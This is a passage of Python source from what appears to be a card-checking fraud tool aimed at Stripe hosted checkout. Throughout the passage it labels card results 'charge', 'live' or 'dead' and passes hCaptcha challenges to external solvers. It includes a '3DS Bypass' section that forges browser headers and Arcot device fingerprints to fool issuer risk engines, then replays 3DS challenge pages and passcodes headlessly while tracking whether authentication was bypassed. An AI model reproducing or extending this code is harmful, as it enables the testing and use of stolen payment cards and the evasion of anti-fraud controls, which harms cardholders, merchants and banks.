                return {"status": "error", "msg": f"Confirm returned non-JSON: {raw_confirm[:120].strip()}"}

            cj_err = cj.get("error") or {}
            cj_code = str(cj_err.get("code") or "") if isinstance(cj_err, dict) else ""
            if attempt == 0 and cj_code == "checkout_amount_mismatch":
                # Automatic tax / promo finalized after our init snapshot; the
                # SPA re-inits, re-renders the new total and submits again.
                # Mirror that: refresh init, rebuild the amount block, retry once.
                try:
                    rr = sess.post(
                        f"https://api.stripe.com/v1/payment_pages/{cs}/init",
                        data=_init_form(pk, fp),
                        headers=headers,
                        timeout=30,
                    )
                    ref = rr.json()
                except Exception as e:
                    return {"status": "error", "msg": f"Init refresh failed: {e}"}
                if not isinstance(ref, dict) or ref.get("error") or not ref.get("init_checksum"):
                    break
                init = ref
                init["_init_ts"] = time.time()
                checksum = ref["init_checksum"]
                old_amount = amount
                amount = _amount_from_init(ref)
                _dbg("confirm.amount_retry", old=old_amount, new=amount)
                confirm_data["expected_amount"] = str(amount)
                if "expected_amount_on_bca" in confirm_data:
                    confirm_data["expected_amount_on_bca"] = str(amount)
                for k in [k for k in confirm_data if k.startswith("last_displayed_line_item_group_details[")]:
                    confirm_data.pop(k, None)
                _apply_displayed_totals(confirm_data, ref)
                continue
            break

        def _out(res):
            res["next_init_checksum"] = nics
            return res

        nics = cj.get("init_checksum") or ""
        if "checksum" in cj_code.lower():
            # js_checksum format drifted from the live build — visible drift signal,
            # do not attempt a blind rebuild.
            logger.warning("confirm rejected checksum (code=%s) — js_checksum drift", cj_code)
            return _out({"status": "error", "msg": "Checksum rejected"})

    if cj.get("status") == "succeeded":
        return _out({"status": "charge", "msg": "Payment Successful"})

    pi_data = cj.get("payment_intent") or {}
    if not isinstance(pi_data, dict):
        pi_data = {}
    # sdk is initialized unconditionally: the later no-source branch reads it
    # even when pi_data isn't a dict (previously it was only bound inside the
    # isinstance branches and could raise NameError).
    sdk: dict = {}
    next_action = {}
    if isinstance(pi_data, dict):
        na = pi_data.get("next_action") or {}
        if isinstance(na, dict):
            next_action = na.get("use_stripe_sdk") or {}
    action_type = next_action.get("type", "") if isinstance(next_action, dict) else ""

    # hCaptcha / intent_confirmation_challenge
    if action_type == "intent_confirmation_challenge":
        stripe_js = next_action.get("stripe_js") or {}
        verify_url = stripe_js.get("verification_url", "") if isinstance(stripe_js, dict) else ""
        rqdata = stripe_js.get("rqdata", "") if isinstance(stripe_js, dict) else ""
        # site_key/vendor let an external solver render the real widget; the
        # live SPA reads exactly these off the same use_stripe_sdk block.
        site_key = stripe_js.get("site_key", "") if isinstance(stripe_js, dict) else ""
        vendor = stripe_js.get("captcha_vendor_name", "") if isinstance(stripe_js, dict) else ""

        if verify_url and rqdata:
            pi_secret = pi_data.get("client_secret", "")
            try:
                vr = sess.post(
                    f"https://api.stripe.com{verify_url}",
                    data={"key": pk, "client_secret": pi_secret},
                    headers=headers,
                    timeout=30,
                )
                vj = vr.json()
            except Exception:
                return _out({"status": "error", "msg": "hCaptcha verify request failed"})

            vstatus = vj.get("status", "")
            if vstatus == "succeeded":
                return _out({"status": "charge", "msg": "Payment Successful"})
            if vstatus == "requires_payment_method":
                lpe = vj.get("last_payment_error") or {}
                msg = lpe.get("message") or lpe.get("decline_code") or "Declined"
                res = _classify(msg if isinstance(msg, str) else json.dumps(vj))
                return _out(res if res else {"status": "dead", "msg": msg})
            if vstatus == "requires_action":
                v_na = vj.get("next_action") or {}
                v_sdk = (v_na.get("use_stripe_sdk") or {}) if isinstance(v_na, dict) else {}
                v_3ds_source = v_sdk.get("three_d_secure_2_source") if isinstance(v_sdk, dict) else None
                v_server_tid = v_sdk.get("server_transaction_id") if isinstance(v_sdk, dict) else None

                if v_3ds_source:
                    return _out({
                        "status": "3ds",
                        "msg": "3DS Detected",
                        "3ds_data": _build_3ds_data(
                            v_sdk, v_3ds_source, v_server_tid, pk,
                            vj.get("id") or pi_data.get("id", ""),
                            vj.get("client_secret") or pi_secret,
                            ua_str, fp, proxy,
                        ),
                    })

                return _out({
                    "status": "hcaptcha",
                    "msg": "hCaptcha Required",
                    "hcaptcha": True,
                    "hcaptcha_data": {
                        "pk": pk,
                        "pi_id": pi_data.get("id", ""),
                        "pi_secret": pi_secret,
                        "verify_url": verify_url,
                        "rqdata": rqdata,
                        "site_key": site_key,
                        "captcha_vendor_name": vendor,
                        "fp": _fp_payload(fp),
                        "proxy": proxy,
                    },
                })
            return _out({"status": "dead", "msg": f"PI status: {vstatus}"})

        return _out({
            "status": "hcaptcha",
            "msg": "hCaptcha Required",
            "hcaptcha": True,
            "hcaptcha_data": {
                "pk": pk,
                "pi_id": pi_data.get("id", ""),
                "pi_secret": pi_data.get("client_secret", ""),
                "verify_url": "",
                "rqdata": "",
                "fp": _fp_payload(fp),
                "proxy": proxy,
            },
        })

    # No next_action — hard decline
    if not pi_data.get("next_action"):
        res = _classify(raw_confirm)
        if res:
            if res["status"] == "dead" and res["msg"] == "Session Voided":
                return _out({"status": "site_dead", "msg": "Session Voided"})
            return _out(res)
        msg = _extract_error(cj)
        if msg != "Payment Failed":
            return _out({"status": "dead", "msg": msg})

    # 3DS — return data for caller to handle bypass with progress message
    source = None
    server_tid = None
    secret = None
    pi_id = None
    if isinstance(pi_data, dict):
        na = pi_data.get("next_action") or {}
        sdk = na.get("use_stripe_sdk") if isinstance(na, dict) else {}
        if not isinstance(sdk, dict):
            sdk = {}
        source = sdk.get("three_d_secure_2_source")
        server_tid = sdk.get("server_transaction_id")
        secret = pi_data.get("client_secret")
        pi_id = pi_data.get("id")

    if not source:
        if (pi_data.get("status") or "") == "succeeded":
            return _out({"status": "charge", "msg": "Payment Successful (No 3DS)"})
        sdk_type = str(sdk.get("type") or "")
        if "redirect" in sdk_type or sdk.get("source_redirect") or sdk.get("redirect_url"):
            # 3DS1 fallback — the SPA opens a 3ds1-modal at use_stripe_sdk.stripe_js
            return _out({
                "status": "dead",
                "msg": "3DS1 Redirect Required",
                "3ds1_url": sdk.get("stripe_js") or "",
            })
        res = _classify(raw_confirm)
        return _out(res if res else {"status": "dead", "msg": _extract_error(cj)})

    return _out({
        "status": "3ds",
        "msg": "3DS Detected",
        "3ds_data": _build_3ds_data(
            sdk, source, server_tid, pk, pi_id, secret, ua_str, fp, proxy,
        ),
    })


# ── 3DS Bypass ───────────────────────────────────────────────────────────────


def _3ds_headers(fp_lang, ua_str, ch_platform='"Windows"', mobile=False):
    return {
        "accept": "application/json",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": f"{fp_lang},en;q=0.9",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com",
        "priority": "u=1, i",
        "referer": "https://js.stripe.com/",
        "sec-ch-ua": _SEC_CH_UA,
        "sec-ch-ua-mobile": "?1" if mobile else "?0",
        "sec-ch-ua-platform": ch_platform,
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        # authenticate goes js.stripe.com -> api.stripe.com: same registrable domain
        "sec-fetch-site": "same-site",
        "user-agent": ua_str,
    }


def _stripe_3ds_authenticate(sess, headers, source, browser_json, pk, extra=None, version=None):
    """Direct call to Stripe's native 3DS2 authenticate endpoint."""
    data = {
        "source": source,
        "browser": browser_json,
        # hosted checkout reports device support from the hosted frame
        "one_click_authn_device_support[hosted]": "false",
        "one_click_authn_device_support[same_origin_frame]": "false",
        "one_click_authn_device_support[spc_eligible]": "true",
        "one_click_authn_device_support[webauthn_eligible]": "false",
        "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
        "key": pk,
        # stripe.js appends the bundle's API version as a body field
        "_stripe_version": version or _STRIPE_VERSION,
    }
    if extra:
        data.update(extra)
    _dbg("authenticate.post", source=source, extra=sorted(extra or {}))
    _dump("authenticate_request", json.dumps(data, indent=2))
    r = sess.post("https://api.stripe.com/v1/3ds2/authenticate", data=data, headers=headers, timeout=60)
    _dbg("authenticate.status", status=getattr(r, "status_code", 0), bytes=len(getattr(r, "text", "") or ""))
    _dump("authenticate_response", getattr(r, "text", "") or "")
    try:
        out = r.json()
    except Exception:
        _dbg("authenticate.not_json", body=getattr(r, "text", "")[:200])
        return None
    ares = (out or {}).get("ares") or {}
    _dbg("authenticate.answer", state=(out or {}).get("state"),
         id=(out or {}).get("id"),
         mandated=(ares.get("acsChallengeMandated") if isinstance(ares, dict) else ""),
         acs_url=(ares.get("acsURL") if isinstance(ares, dict) else ""),
         error=(out or {}).get("error"))
    if str((out or {}).get("state")) not in ("challenge_required", "succeeded"):
        body = getattr(r, "text", "") or ""
        try:
            with open("3ds_last_authenticate.json", "w", encoding="utf-8") as f:
                f.write(body)
        except Exception:
            pass
        _dbg("authenticate.body", file="3ds_last_authenticate.json", bytes=len(body))
    return out


def _extract_trampoline(body):
    """Rebuild the exact `fingerprintData` value the real client forwards.

    The ACS notification endpoint answers with
    <script id="trampoline-payload">b64</script>; /3d_secure_2/trampoline.js
    decodes it once and postMessages {type:"3ds2-trampoline", data:<b64 json>}.
    stripe.js stores that whole object as `fingerprintResult.fingerprintData`
    and JSON.stringify puts it inline in `browser`, so the value handed back
    here must be the same object, not the raw page text.
    Returns "" when the body is not a trampoline page.
    """
    if not body:
        return ""
    m = re.search(
        r"id=['\"]trampoline-payload['\"][^>]*>(.*?)</script>", body, re.S
    )
    if not m:
        return ""
    raw = re.sub(r"\s+", "", m.group(1))
    if not raw:
        return ""
    try:
        decoded = base64.b64decode(raw + "=" * (-len(raw) % 4)).decode()
    except Exception:
        return ""
    return json.dumps({"type": "3ds2-trampoline", "data": decoded},
                      separators=(",", ":"))


def _arcot_device_profile(ua_str, server_tid, device):
    """Build the Arcot fingerprintjs/device-data payloads from the same
    fingerprint used by the rest of the flow.

    The old code hard-coded 1536x864, en-US and America/New_York/300, so an
    Arcot ACS saw a device that contradicted the UA/screen/TZ sent on
    authenticate. Values are now derived from the active `3ds_data`/Fingerprint.
    """
    d = device or {}

    def _int(key, default):
        try:
            return int(d.get(key))
        except (TypeError, ValueError):
            return default

    width = _int("screen_w", 1536)
    height = _int("screen_h", 864)
    lang = d.get("browser_lang") or "en-US"
    zone = d.get("browser_zone") or "America/New_York"
    tz = _int("browser_tz", 300)
    platform = d.get("platform") or "Win32"
    fp_id = hashlib.md5((ua_str + "|" + (server_tid or "")).encode()).hexdigest()
    info = {
        "audio": 123.95783746962843,
        "colorGamut": "p3", "dyanmicRange": True,
        "hardwareConcurrency": 8,
        "height": height,
        "language": lang, "motionReduced": False,
        "openDatabase": False, "platform": platform,
        "timezone": zone, "touchSupport": [0, False, False],
        "userAgent": ua_str, "webgl": [],
        "webglVendorAndRenderer": "Google Inc. (NVIDIA)",
        "width": width, "fingerprintHash": fp_id,
    }
    device_data = {
        "VERSION": "2.0",
        "MFP": {
            "Browser": {"UserAgent": ua_str, "Vendor": "Google Inc.",
                        "VendorSubID": "", "BuildID": "20030107",
                        "CookieEnabled": True},
            "IEPlugins": {},
            "NetscapePlugins": {"Chromium PDF Viewer": "", "PDF Viewer": ""},
            "Screen": {"FullHeight": height, "AvlHeight": height,
                       "FullWidth": width, "AvlWidth": width,
                       "ColorDepth": 24, "PixelDepth": 24},
            "System": {"Platform": platform, "systemLanguage": lang,
                       "Timezone": tz},
        },
        "ExternalIP": "",
    }
    return fp_id, info, device_data


def _run_3ds_method(sess, method_url, server_tid, ua_str, referer="https://js.stripe.com/",
                    accept_language="en-US,en;q=0.9", merchant="", source="",
                    device=None):
    """EMV 3DS 'method' step: what the hidden iframe posts to the ACS.

    Returns (ok, captured, fingerprint_data): ok is the 2xx/3xx POST result;
    captured is True only when the notification loop completed; fingerprint_data
    is the trampoline payload the real SPA forwards as browser.fingerprintData.
    """
    if not method_url:
        return False, False, ""
    _dbg("method.start", url=method_url, tid=server_tid, merchant=merchant)
    payload = {"threeDSServerTransID": server_tid}
    # The SPA only includes the callback URL when it knows both endpoints;
    # otherwise the ACS falls back to server-side completion polling.
    if merchant and source:
        payload["threeDSMethodNotificationURL"] = (
            f"https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{source}"
        )
    # Standard PADDED base64 — the ACS decodes with a strict decoder.
    method_data = base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()
    method_headers = {
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": ua_str,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": accept_language,
        "origin": "https://js.stripe.com",
        "referer": referer,
        "sec-fetch-dest": "iframe",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "cross-site",
    }
    # Real fingerprint iframe is cross-site: no Stripe cookies ride on it. Pop
    # the session Cookie header for the whole call, restore in finally (cffi
    # session headers are dict-like — guard anyway).
    cookie = None
    try:
        cookie = sess.headers.pop("Cookie", None)
    except Exception:
        cookie = None
    try:
        try:
            # worker.js: some ACS fronts (VCAS/Arcot) want a GET warm-up first.
            if ("arcot.com" in method_url or "vcas.visa.com" in method_url):
                try:
                    sess.get(method_url, headers={
                        "user-agent": ua_str,
                        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "sec-fetch-site": "cross-site",
                        "sec-fetch-mode": "navigate",
                        "sec-fetch-dest": "iframe",
                    }, timeout=30)
                    _dbg("method.get_warmup", url=method_url)
                except Exception:
                    pass
            r = sess.post(
                method_url,
                data={"threeDSMethodData": method_data},
                headers=method_headers,
                timeout=30,
            )
            _dump("method_request", json.dumps({"url": method_url,
                                                "threeDSMethodData": method_data}, indent=2))
            # Some ACS fronts (F5) 500 on the first touch but set TS cookies; one
            # warm retry is cheap and matches what a browser retry does.
            if not (200 <= getattr(r, "status_code", 500) < 400):
                time.sleep(1.0)
                r = sess.post(
                    method_url,
                    data={"threeDSMethodData": method_data},
                    headers=method_headers,
                    timeout=30,
                )
        except Exception:
            return False, False, ""
        _dbg("method.post", status=getattr(r, "status_code", 0), bytes=len(r.text or ""))
        _dump("method_page", r.text or "")
        if not (200 <= getattr(r, "status_code", 500) < 400):
            return False, False, ""
        # worker.js Arcot device fingerprint extras: the riskminder page normally
        # posts these itself from browser JS. Replay the two documented calls so
        # Arcot's RBA sees a real device profile instead of an empty one.
        if "arcot.com" in method_url and "/content-server/" in method_url:
            base = method_url.split("/content-server/")[0]
            fp_id, fp_info, device_data = _arcot_device_profile(
                ua_str, server_tid, device)
            b64_info = base64.b64encode(json.dumps(
                fp_info, separators=(",", ":")).encode()).decode()
            try:
                sess.post(base + "/content-server/api/tds2-fingerprintjs",
                          data=json.dumps({
                              "fingerprintId": fp_id, "txnid": server_tid or "",
                              "tm_deviceid": "", "tm_devicdata": ua_str,
                              "b64DeviceInfo": b64_info,
                          }, separators=(",", ":")),
                          headers={"user-agent": ua_str,
                                   "content-type": "application/json",
                                   "origin": "https://js.stripe.com",
                                   "referer": method_url}, timeout=30)
                _dbg("method.arcot_fpjs", fp=fp_id)
            except Exception as e:
                _dbg("method.arcot_fpjs_error", err=e)
            dev_url = method_url.replace(
                "/tds-method", f"/tds-method-post-device-data/{server_tid}")
            if dev_url != method_url:
                notif = (f"https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{source}"
                         if merchant and source else "")
                try:
                    sess.post(dev_url, data={
                        "threeDSServerTransId": server_tid or "",
                        "threeDSMethodNotificationURL": notif,
                        "deviceData": json.dumps(device_data, separators=(",", ":")),
                        "scriptTimings": json.dumps({
                            "tds_post_data_form_submit": "graceful"}, separators=(",", ":")),
                    }, headers={"user-agent": ua_str,
                                "content-type": "application/x-www-form-urlencoded",
                                "origin": "https://js.stripe.com",
                                "referer": method_url}, timeout=30)
                    _dbg("method.arcot_device_data", url=dev_url)
                except Exception as e:
                    _dbg("method.arcot_device_error", err=e)
        # ACS echo hop: the returned page self-submits threeDSMethodData to the
        # notification URL — replay that POST so the fingerprint is "captured".
        # Some ACS fronts (e.g. Capital One) return no echo form at all (JS or
        # empty body); fall back to POSTing our own payload straight to the
        # notification URL — the same hooks.stripe.com endpoint the ACS would
        # have hit, so the server records method completion either way.
        # Meta-refresh redirects carrying the payload in the URL are not handled
        # (rare); a failed echo never fails the overall call.
        captured = False
        fp_data = ""
        try:
            body = r.text or ""
            # Directly-served trampoline: the ACS redirected the iframe to the
            # notification endpoint itself.
            fp_data = _extract_trampoline(body)
            m_val = re.search(
                r"name=['\"]threeDSMethodData['\"][^>]*value=['\"]([^'\"]+)['\"]", body
            ) or re.search(
                r"value=['\"]([^'\"]+)['\"][^>]*name=['\"]threeDSMethodData['\"]", body
            )
            m_act = re.search(r"action=['\"]([^'\"]+)['\"]", body)
            if m_val and m_act:
                nr = sess.post(
                    html.unescape(m_act.group(1)),
                    data={"threeDSMethodData": html.unescape(m_val.group(1))},
                    headers={
                        "content-type": "application/x-www-form-urlencoded",
                        "user-agent": ua_str,
                        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "accept-language": accept_language,
                        "origin": "https://js.stripe.com",
                        "referer": "https://js.stripe.com/",
                        "sec-fetch-dest": "iframe",
                        "sec-fetch-mode": "navigate",
                        "sec-fetch-site": "cross-site",
                    },
                    timeout=30,
                )
                captured = 200 <= getattr(nr, "status_code", 500) < 400
                fp_data = _extract_trampoline(getattr(nr, "text", "")) or fp_data
            elif merchant and source:
                # No echo form — direct-notify Stripe's fingerprint hook. The
                # real ACS notifies with its own bare `{threeDSServerTransID}`
                # payload, not the method envelope, and stripe.js forwards that
                # as `fingerprintData` verbatim.
                min_data = base64.b64encode(json.dumps(
                    {"threeDSServerTransID": payload["threeDSServerTransID"]},
                    separators=(",", ":")).encode()).decode()
                nr = sess.post(
                    f"https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{source}",
                    data={"threeDSMethodData": min_data},
                    headers={
                        "content-type": "application/x-www-form-urlencoded",
                        "user-agent": ua_str,
                        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "accept-language": accept_language,
                        "origin": _origin(method_url) or "https://js.stripe.com",
                        "referer": "https://js.stripe.com/",
                        "sec-fetch-dest": "iframe",
                        "sec-fetch-mode": "navigate",
                        "sec-fetch-site": "cross-site",
                    },
                    timeout=30,
                )
                captured = 200 <= getattr(nr, "status_code", 500) < 400
                fp_data = min_data if captured else fp_data
            elif fp_data:
                captured = True
        except Exception:
            captured = False
        _dbg("method.done", captured=captured, fp_len=len(fp_data))
        return True, captured, _fp_shape(fp_data)
    finally:
        if cookie:
            try:
                sess.headers["Cookie"] = cookie
            except Exception:
                pass


def _poll_final_pi(sess, headers, pi_id, pk, secret):
    final = {}
    raw_final = ""
    got_response = False
    # Retry budget: the common case resolves in a couple of tries (frictionless
    # auth can take a while to land on the PI). Each request is separately
    # bounded by the 30s timeout, so this is a budget, not a hard ceiling.
    for attempt in range(12):
        try:
            fr = sess.get(
                f"https://api.stripe.com/v1/payment_intents/{pi_id}",
                params={"key": pk, "is_stripe_sdk": "false", "client_secret": secret},
                headers=headers,
                timeout=30,
            )
            raw_final = fr.text
            final = fr.json()
            got_response = True
            _dump("pi_final", raw_final or "")
        except Exception as e:
            logger.warning("final PI GET failed (attempt %d): %s", attempt + 1, e)
            if attempt < 11:
                time.sleep(3)
            continue
        if final.get("status") in ("succeeded", "requires_payment_method"):
            break
        _dbg("pi.wait", attempt=attempt + 1, status=final.get("status"))
        if attempt < 11:
            time.sleep(3)
    _dbg("pi.final", status=final.get("status"),
         code=(final.get("last_payment_error") or {}).get("code"),
         decline=(final.get("last_payment_error") or {}).get("decline_code"),
         charge=(final.get("last_payment_error") or {}).get("charge"))
    return got_response, raw_final, final


def _poll_pi_window(sess, headers, pi_id, pk, secret, ms):
    """Short PI poll used after a CReq POST (worker-style flash-close settle).

    Returns the terminal PI dict, or None when the intent is still
    `requires_action`/`processing` when the window closes.
    """
    end = time.time() + max(0, ms) / 1000.0
    last = {}
    while time.time() < end:
        try:
            fr = sess.get(
                f"https://api.stripe.com/v1/payment_intents/{pi_id}",
                params={"key": pk, "is_stripe_sdk": "false", "client_secret": secret},
                headers=headers,
                # honor the settle window even when the network stalls
                timeout=max(0.1, min(30.0, end - time.time())),
            )
            last = fr.json()
        except Exception:
            time.sleep(0.5)
            continue
        st = str((last or {}).get("status") or "")
        if st in ("succeeded", "requires_payment_method", "canceled",
                  "processing", "requires_capture"):
            _dbg("settle.pi", status=st,
                 code=((last.get("last_payment_error") or {}).get("code")))
            return last
        time.sleep(0.5)
    _dbg("settle.timeout", status=(last or {}).get("status"), ms=ms)
    return None


def _settle_outcome(pi):
    """Map a flash-close PI result to the tool's status vocabulary."""
    st = str((pi or {}).get("status") or "")
    lpe = (pi or {}).get("last_payment_error") or {}
    code = str(lpe.get("code") or "")
    decline_code = str(lpe.get("decline_code") or "")
    message = str(lpe.get("message") or "")
    low = " ".join((code, decline_code, message)).lower()
    auth_failed = ("authentication_failure" in low
                   or "failed authentication" in low
                   or "authentication failed" in low)
    canceled = st == "canceled" or "canceled" in low
    if st == "succeeded":
        return {"status": "charge", "msg": "Payment Successful", "bypassed": True}
    if code == "payment_intent_authentication_failure":
        return {"status": "dead", "msg": "3DS Auth Failed", "bypassed": False}
    if lpe.get("charge") or decline_code or message or code:
        res = _classify(json.dumps(pi))
        msg = ((res or {}).get("msg") or decline_code
               or message or code or f"PI {st or 'unknown'}")
        # A charge id or a real issuer/processor error is authorization
        # evidence. Auth failures and canceled intents are not bypasses.
        evidence = bool(lpe.get("charge") or decline_code or code
                        or (message and res))
        return {"status": "dead", "msg": msg,
                "bypassed": bool(evidence and not auth_failed and not canceled)}
    if st == "requires_capture":
        return {"status": "live", "msg": "Processing", "bypassed": True}
    if st == "processing":
        return {"status": "live", "msg": "Processing", "bypassed": False}
    return {"status": "dead", "msg": f"PI {st or 'unknown'}", "bypassed": False}


def _walk_3ds_challenge(sess, acs_url, creq, ua_str, accept_language, otp=None):
    """Walk an ACS challenge page headlessly.

    POSTs the creq, then follows auto-submitting forms / meta refreshes and, when
    `otp` is supplied, submits a passcode (`otp` may be a callable that returns
    the next code, in which case a rejected code re-asks on the same page).
    Returns a dict:
      {"outcome": "completed"|"otp_required"|"stuck", "page": html,
       "posts": [...], "cres": <CRes JSON string>, "otp_form": {...}}
    completed    -> a CRes is available; caller forwards it to
                    /v1/3ds2/challenge_complete and polls the PI.
    otp_required -> the page demands a passcode the cardholder must supply;
                    otp_form carries the action URL + field map to submit into.
    stuck        -> page shape unrecognized; caller falls back (handoff file).
    """
    if not acs_url or not creq:
        return {"outcome": "stuck", "page": "", "posts": [], "cres": "", "otp_form": None}
    headers = {
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": ua_str,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": accept_language,
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
        "sec-fetch-dest": "iframe",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "cross-site",
    }
    posts = []
    url, data = acs_url, {"creq": creq}
    page = ""
    _dbg("walk.start", acs=acs_url, creq_len=len(creq), otp=bool(otp))
    try:
        for _ in range(5):  # bounded hop count: creq POST + auto-submits/OTP
            _dbg("walk.hop", hop=_ + 1, url=url, form=bool(data))
            r = sess.post(url, data=data, headers=headers, timeout=30)
            page = r.text or ""
            _dump(f"walk{_ + 1}_request", json.dumps({"url": url, "data": data}, indent=2))
            _dump(f"walk{_ + 1}_page", page)
            posts.append({"url": url, "status": r.status_code})
            _dbg("walk.page", hop=_ + 1, status=getattr(r, "status_code", 0),
                 bytes=len(page), otp_page=_is_otp_page(page),
                 cres=bool(_find_cres(page)))
            if not (200 <= getattr(r, "status_code", 500) < 400):
                return {"outcome": "stuck", "page": page, "posts": posts,
                        "cres": "", "otp_form": None}

            # Cardinal 2.1.0: a credential chooser is not a gate. Advance it to
            # the VALIDATE page, then evaluate that page in this same hop.
            try:
                adv = _cardinal_advance(sess, page, url, headers)
            except Exception as e:
                adv = None
                _dbg("walk.cardinal_error", err=e)
            if adv and adv.get("page"):
                page, url = adv["page"], adv["url"]
                _dump(f"walk{_ + 1}_cardinal", page)
                _dbg("walk.cardinal", phase=adv.get("step"), bytes=len(page))

            # Challenge forms: a passcode field needs a code, a choice step
            # (radio group) advances on its own. Both are submitted before any
            # CRes already sitting on the page is trusted — a re-rendered gate
            # carries a stale `transStatus: "U"` CRes with the input still open.
            form = _otp_form(page, url)
            if form is None and _is_otp_page(page):
                acs_data = _acs_data(page)
                if acs_data:
                    # Capital One renders its passcode form in JS, so there is
                    # no HTML <form> to parse. Keep the gate branch usable
                    # with a synthetic form; the code itself is sent by
                    # `_acs_validate`, never by a form POST.
                    form = {
                        "kind": "spa",
                        "action": url,
                        "field": "challengeHTMLDataEntry",
                        "fields": {
                            key: acs_data.get(key) or ""
                            for key in (
                                "threeDSServerTransID", "acsTransID",
                                "challengeToken", "policyProcessID",
                                "exitInput", "resendInput",
                            )
                        },
                    }
            if form is None and not _find_cres(page):
                # MDES spinner hops: a hidden-only form is just a transport
                # step, replay it verbatim (incl. the JS-error marker the real
                # page appends when its signal collector cannot run).
                hf = _hidden_form(page, url)
                if hf:
                    if re.search(r"authpreauth", page, re.I):
                        hf["fields"]["preAuthJsError"] = "Y"
                    _dbg("walk.hidden_hop", url=hf["action"],
                         fields=sorted(hf["fields"]))
                    url, data = hf["action"], hf["fields"]
                    continue
            gate = bool(form and form["field"])
            if form and (otp or not gate):
                reask = callable(otp)
                replayed = False
                # The ACS's own answer (CRes/session data/notify URL) is kept
                # even when the code is rejected — see the `otp_required`
                # return below.
                answer_cres = ""
                answer_sd = ""
                answer_notify = ""
                # Up to three passcodes on the same page: a rejected one keeps
                # the ACS gate open, so only the CReq would be wasted by a
                # re-walk.
                while True:
                    code = ""
                    if gate:
                        code = otp() if reask else otp
                        if not code:
                            break
                    _dbg("walk.otp_submit", code=code, choice=not gate,
                         via_validate=bool(_acs_data(page)))
                    # ACS SPA first: it answers JSON with the CRes instead of
                    # re-rendering the gate, so no form replay is involved.
                    answer = _acs_validate(sess, page, url, code) if _acs_data(page) else None
                    if answer is None:
                        # Plain HTML gate: replay the form (with the passcode
                        # when there is one) and let the hop loop read the
                        # rendered answer.
                        payload = dict(form["fields"])
                        if code:
                            payload[form["field"]] = code
                        url, data = form["action"], payload
                        replayed = True
                        # A one-shot code is spent once a gate took it; a
                        # choice step keeps it for the gate further along. A
                        # callable keeps prompting for itself.
                        if gate and not reask:
                            otp = ""
                        break
                    posts.append({"url": _acs_validate_url(page, url),
                                  "status": answer.get("_status", 200),
                                  "state": answer.get("transactionState")})
                    cres = _decode_cres(answer.get("encodedResponse"))
                    # Keep the ACS answer even on a wrong code: a rejected
                    # `validate` still returns a CRes (Capital One answers
                    # `state: "ERROR"` with one), and the DS needs it plus the
                    # ACS's own notification URL.
                    # Never let a later empty/error validate erase a useful
                    # CRes/session-data/notify captured on an earlier attempt.
                    if cres:
                        answer_cres = cres
                    answer_sd = (answer.get("encodedThreeDsSessionData")
                                 or answer_sd)
                    answer_notify = (html.unescape(answer.get("notificationUrl") or "")
                                     or answer_notify)
                    _dbg("walk.otp_answer", state=answer.get("transactionState"),
                         status=answer.get("_status"), cres=bool(cres),
                         auth=_acs_authenticated(answer.get("transactionState"), cres))
                    if cres and _acs_authenticated(
                        answer.get("transactionState"), cres
                    ):
                        _acs_notify(sess, answer, headers)
                        return {"outcome": "completed", "page": page,
                                "posts": posts, "cres": cres, "otp_form": None}
                    # Wrong/expired code: ask again while the gate is open.
                    if not reask:
                        break
                if replayed:
                    time.sleep(0.8)
                    continue
                _dbg("walk.done", outcome="otp_required", via="otp_exhausted",
                     cres=bool(answer_cres), session_data=bool(answer_sd),
                     notify=bool(answer_notify))
                return {"outcome": "otp_required", "page": page, "posts": posts,
                        "cres": answer_cres, "otp_form": form,
                        "session_data": answer_sd, "notify": answer_notify}

            # A CRes on the page is the finish line: the caller forwards it to
            # 3ds2/challenge_complete (what the SPA does with the postMessage).
            # A terminal page also auto-submits the CRes to the hook — replay
            # that, since headless nothing runs the JS.
            cres = _find_cres(page)
            if cres:
                b64 = base64.b64encode(cres.encode()).decode()
                m_notif = re.search(r"<NotificationUrl>(.*?)</NotificationUrl>", page, re.S | re.I)
                m_sd = re.search(r"<ThreeDSSessionData>(.*?)</ThreeDSSessionData>", page, re.S | re.I)
                posted = False
                if m_notif:
                    if os.environ.get("STRIPE_NO_NOTIFY") != "1":
                        _post_cres(sess, html.unescape(m_notif.group(1).strip()), b64,
                                   headers, html.unescape(m_sd.group(1).strip()) if m_sd else "")
                        posted = True
                else:
                    nf = _notify_form(page)
                    if nf:
                        if os.environ.get("STRIPE_NO_NOTIFY") != "1":
                            _post_cres(sess, nf["action"], b64, headers,
                                       (nf.get("fields") or {}).get("threeDSSessionData", ""))
                            posted = True
                _dbg("walk.done", outcome="completed", via="page_cres", notify=posted)
                return {"outcome": "completed", "page": page, "posts": posts,
                        "cres": cres, "otp_form": None,
                        "session_data": html.unescape(m_sd.group(1).strip()) if m_sd else ""}

            if gate:
                _dbg("walk.done", outcome="otp_required", via="gate")
                return {"outcome": "otp_required", "page": page, "posts": posts,
                        "cres": "", "otp_form": form}

            # No CRes but a meta-refresh/JS redirect chain: follow one hop.
            m_meta = re.search(r'http-equiv=["\']refresh["\'][^>]*url=([^"\'>]+)', page, re.I)
            if m_meta:
                nxt = html.unescape(m_meta.group(1).strip())
                if re.match(r"^https?://", nxt):
                    url, data = nxt, {}
                    time.sleep(1.0)
                    continue
            return {"outcome": "stuck", "page": page, "posts": posts,
                    "cres": "", "otp_form": None}
        return {"outcome": "stuck", "page": page, "posts": posts,
                "cres": "", "otp_form": None}
    except Exception as e:
        logger.warning("challenge walk failed: %s", e)
